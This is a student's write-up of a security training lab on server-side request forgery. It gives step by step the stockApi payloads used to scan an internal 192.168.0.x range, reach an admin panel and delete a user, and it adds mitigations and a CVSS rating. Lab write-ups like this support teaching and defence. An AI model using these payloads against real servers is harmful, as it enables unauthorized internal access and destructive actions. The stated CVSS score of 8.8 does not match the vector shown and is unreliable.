# Basic SSRF Against Another Back-End System

**Name:** Siddharth R  
**Roll:** 23BCS10076  

![alt text](image-2.png)


## Description

The application is vulnerable to Server-Side Request Forgery (SSRF) in its stock check functionality. The server retrieves resources from user-supplied URLs without properly restricting the destination.

By manipulating the URL parameter, an attacker can force the application server to interact with internal network resources that are not accessible externally. This vulnerability can be used to discover hidden services, perform internal network reconnaissance, and access administrative interfaces.

In this lab, the SSRF vulnerability is exploited to scan the internal `192.168.0.X` network range, identify an administrative interface running on port `8080`, and use it to delete the user `carlos`.

---

## Steps to Exploit

### Phase 1: Identify the SSRF Entry Point

1. Navigate to any product page.
2. Click **Check Stock**.
3. Intercept the request using Burp Suite.
4. Locate the `stockApi` parameter.

Example:

```http
POST /product/stock HTTP/1.1

stockApi=http://stock.weliketoshop.net:8080/product/stock/check
```

5. Send the request to Burp Intruder.

---

### Phase 2: Scan the Internal Network

6. Modify the URL to target the internal network:

```text
http://192.168.0.1:8080/admin
```

7. Highlight the final octet of the IP address:

```text
192.168.0.§1§:8080
```

8. Add a payload position.
9. Configure the payload type:

```text
Numbers
```

10. Configure the payload values:

```text
From: 1
To: 255
Step: 1
```

11. Start the Intruder attack.
12. Review the responses.
13. Sort by HTTP status code.
14. Identify the internal host returning:

```text
HTTP 200 OK
```

15. Record the discovered IP address.

---

### Phase 3: Access the Admin Interface

16. Send the successful request to Burp Repeater.
17. Confirm that the response contains an administrative interface.

Example:

```text
http://192.168.0.25:8080/admin
```

18. Review the response and identify the user deletion endpoint.

---

### Phase 4: Delete the Target User

19. Modify the `stockApi` parameter to:

```text
http://192.168.0.25:8080/admin/delete?username=carlos
```

20. Send the request.
21. The server performs the internal request.
22. The user account is deleted and the lab is solved.

---

## Proof of Concept

### Initial SSRF Request

```http
POST /product/stock HTTP/1.1

stockApi=http://192.168.0.1:8080/admin
```

### Internal Network Enumeration

```text
192.168.0.1 - 192.168.0.255
```

### Successful Discovery

```http
http://192.168.0.25:8080/admin
```

### Administrative Action

```http
POST /product/stock HTTP/1.1

stockApi=http://192.168.0.25:8080/admin/delete?username=carlos
```

### Result

```text
Administrative interface accessed.
User carlos deleted successfully.
```

The server accesses internal systems on behalf of the attacker.

---

## Impact

- Internal network reconnaissance.
- Discovery of hidden services and hosts.
- Access to internal administrative interfaces.
- Unauthorized execution of privileged actions.
- Exposure of internal infrastructure.
- Increased risk of lateral movement within the environment.

---

## Mitigation / Remediation

1. Implement strict allow-list validation for outbound requests.
2. Block access to internal IP address ranges.
3. Restrict requests to localhost and private network ranges.
4. Apply network segmentation and firewall controls.
5. Validate URL schemes, hosts, and ports.
6. Disable unnecessary server-side URL fetching functionality.
7. Conduct regular SSRF security assessments.

---

## CVSS Score

**CVSS v3.1 Score: 8.8 (High)**

**Vector:**

```text
CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N
```

## CVSS Justification

**Attack Vector:** Network (Exploitable remotely through web requests)

**Attack Complexity:** Low (Simple URL manipulation and scanning)

**Privileges Required:** None (No authentication required)

**User Interaction:** None (No victim interaction required)

**Scope:** Unchanged (Impact remains within the application environment)

**Confidentiality Impact:** High (Access to internal services and information)

**Integrity Impact:** High (Ability to perform administrative actions)

**Availability Impact:** None (No direct service disruption observed)

---

## Conclusion

The application is vulnerable to Server-Side Request Forgery because it allows user-controlled URLs to be fetched without adequate validation. By exploiting this weakness, an attacker can perform internal network scanning, discover hidden services, and access administrative functionality. Proper URL validation, network restrictions, and outbound request controls are essential to mitigate SSRF vulnerabilities.
